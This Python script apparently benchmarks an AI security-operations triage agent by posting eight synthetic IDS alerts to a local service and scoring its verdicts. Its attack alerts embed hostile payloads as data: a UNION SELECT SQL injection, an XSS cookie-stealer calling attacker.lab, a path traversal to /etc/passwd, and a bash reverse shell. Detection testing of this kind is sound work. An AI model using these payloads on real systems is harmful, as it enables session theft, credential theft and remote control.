#!/usr/bin/env python3
"""
Quick Simulation Suite for AI-SOC-IDPS Triage Agent.
Sends 5 True Positive attack alerts and 3 False Positive / benign alerts
to http://localhost:8000/simulate and prints benchmark metrics.

Usage:
  python attack-scenarios/simulate_alerts.py
"""

import argparse
import json
import time
import urllib.request

BASE_URL = "http://localhost:8000"

SCENARIOS = [
    # --- 5 TRUE POSITIVES ---
    {
        "expected": "TRUE_POSITIVE",
        "name": "TP-1: SQL Injection (UNION SELECT)",
        "payload": {
            "id": "1700001.1",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100103",
                "level": 12,
                "description": "Custom IDPS: SQL Injection attack detected",
                "mitre": {"id": ["T1190"]},
            },
            "data": {
                "src_ip": "192.168.56.105",
                "dest_ip": "192.168.56.10",
                "dest_port": 3000,
                "http": {
                    "url": "/rest/products/search?q=apple%27%20UNION%20SELECT%20email,password%20FROM%20Users--",
                    "http_user_agent": "sqlmap/1.8",
                },
            },
        },
    },
    {
        "expected": "TRUE_POSITIVE",
        "name": "TP-2: Reflected XSS Payload",
        "payload": {
            "id": "1700001.2",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100104",
                "level": 11,
                "description": "Custom IDPS: Reflected XSS attempt detected",
                "mitre": {"id": ["T1190"]},
            },
            "data": {
                "src_ip": "192.168.56.105",
                "dest_ip": "192.168.56.10",
                "dest_port": 3000,
                "http": {
                    "url": "/#/search?q=%3Cscript%3Efetch(%27http://attacker.lab/steal?c=%27+document.cookie)%3C/script%3E",
                    "http_user_agent": "Mozilla/5.0",
                },
            },
        },
    },
    {
        "expected": "TRUE_POSITIVE",
        "name": "TP-3: SSH Brute-Force Attack",
        "payload": {
            "id": "1700001.3",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100102",
                "level": 11,
                "description": "Custom IDPS: SSH Brute-Force detected (18 failed attempts in 25s)",
                "mitre": {"id": ["T1110"]},
            },
            "data": {
                "src_ip": "192.168.56.105",
                "dest_ip": "192.168.56.10",
                "dest_port": 22,
            },
            "full_log": "Failed password for invalid user admin from 192.168.56.105 port 52411 ssh2 (repeated 18 times in 25s)",
        },
    },
    {
        "expected": "TRUE_POSITIVE",
        "name": "TP-4: Path Traversal / LFI (/etc/passwd)",
        "payload": {
            "id": "1700001.4",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100105",
                "level": 12,
                "description": "Custom IDPS: Path Traversal / LFI attempt detected",
                "mitre": {"id": ["T1083", "T1190"]},
            },
            "data": {
                "src_ip": "192.168.56.105",
                "dest_ip": "192.168.56.10",
                "dest_port": 3000,
                "http": {
                    "url": "/ftp/../../../../etc/passwd%2500.md",
                    "http_user_agent": "curl/8.5.0",
                },
            },
        },
    },
    {
        "expected": "TRUE_POSITIVE",
        "name": "TP-5: Interactive Reverse Shell Payload",
        "payload": {
            "id": "1700001.5",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100106",
                "level": 13,
                "description": "Custom IDPS: Possible Interactive Reverse Shell detected",
                "mitre": {"id": ["T1059"]},
            },
            "data": {
                "src_ip": "192.168.56.105",
                "dest_ip": "192.168.56.10",
                "dest_port": 4444,
            },
            "full_log": "Outbound TCP payload matched: /bin/bash -i >& /dev/tcp/192.168.56.105/4444 0>&1",
        },
    },
    # --- 3 FALSE POSITIVES / BENIGN TRAFFIC ---
    {
        "expected": "FALSE_POSITIVE",
        "name": "FP-1: Benign Blog Search Containing 'union' and 'select'",
        "payload": {
            "id": "1700002.1",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100103",
                "level": 12,
                "description": "Custom IDPS: SQL Injection attack detected",
                "mitre": {"id": ["T1190"]},
            },
            "data": {
                "src_ip": "192.168.56.20",
                "dest_ip": "192.168.56.10",
                "dest_port": 3000,
                "http": {
                    "url": "/blog/search?q=how+to+select+a+credit+union+account",
                    "http_user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0",
                },
            },
        },
    },
    {
        "expected": "FALSE_POSITIVE",
        "name": "FP-2: Single Mistyped Admin SSH Password Followed by Success",
        "payload": {
            "id": "1700002.2",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100102",
                "level": 10,
                "description": "SSH Authentication Failure",
                "mitre": {"id": ["T1110"]},
            },
            "data": {
                "src_ip": "192.168.56.2",
                "dest_ip": "192.168.56.10",
                "dest_port": 22,
            },
            "full_log": "1 failed password for user sysadmin from 192.168.56.2 followed 4 seconds later by Accepted publickey for sysadmin",
        },
    },
    {
        "expected": "FALSE_POSITIVE",
        "name": "FP-3: Authorized Internal Uptime Health Check",
        "payload": {
            "id": "1700002.3",
            "agent": {"name": "victim-ubuntu"},
            "rule": {
                "id": "100101",
                "level": 10,
                "description": "Custom IDPS: Port check from internal monitoring host",
                "mitre": {"id": ["T1046"]},
            },
            "data": {
                "src_ip": "127.0.0.1",
                "dest_ip": "127.0.0.1",
                "dest_port": 3000,
                "http": {
                    "url": "/healthz",
                    "http_user_agent": "Prometheus/2.54.0",
                },
            },
            "full_log": "Scheduled 30s health check on /healthz from localhost monitoring agent",
        },
    },
]


def post_json(path: str, data: dict) -> dict:
    req = urllib.request.Request(
        f"{BASE_URL}{path}",
        data=json.dumps(data).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=60) as resp:
        return json.loads(resp.read().decode("utf-8"))


def get_json(path: str) -> dict:
    with urllib.request.urlopen(f"{BASE_URL}{path}", timeout=10) as resp:
        return json.loads(resp.read().decode("utf-8"))


def delete_path(path: str) -> None:
    req = urllib.request.Request(f"{BASE_URL}{path}", method="DELETE")
    with urllib.request.urlopen(req, timeout=10):
        pass


def main() -> None:
    parser = argparse.ArgumentParser(description="Run AI-SOC-IDPS 8-scenario benchmark")
    parser.add_argument("--delay", type=float, default=4.0, help="Seconds to pause between alerts (default: 4.0)")
    parser.add_argument("--no-reset", action="store_true", help="Keep existing SQLite alert history")
    args = parser.parse_args()

    if not args.no_reset:
        delete_path("/alerts")

    correct = 0
    print(f"Running {len(SCENARIOS)} simulation scenarios against {BASE_URL} (delay={args.delay}s)...\n")
    for idx, item in enumerate(SCENARIOS):
        res = post_json("/simulate", item["payload"])
        rec = res["record"]
        verdict = rec["triage"]["verdict"]
        conf = rec["triage"]["confidence"]
        lat = rec["latency_seconds"]
        matched = verdict == item["expected"]
        if matched:
            correct += 1
        status = "MATCH" if matched else "DIFF "
        print(f"[{status}] {item['name']}")
        print(f"        Expected: {item['expected']:<14} | AI: {verdict:<14} ({conf}%) | {lat:.2f}s")
        print(f"        Action:   {rec['soar_action_taken']}\n")
        if idx < len(SCENARIOS) - 1 and args.delay > 0:
            time.sleep(args.delay)

    metrics = get_json("/metrics")
    print("=" * 65)
    print(f"Accuracy on benchmark: {correct}/{len(SCENARIOS)}")
    print("Service /metrics:", json.dumps(metrics, indent=2))


if __name__ == "__main__":
    main()
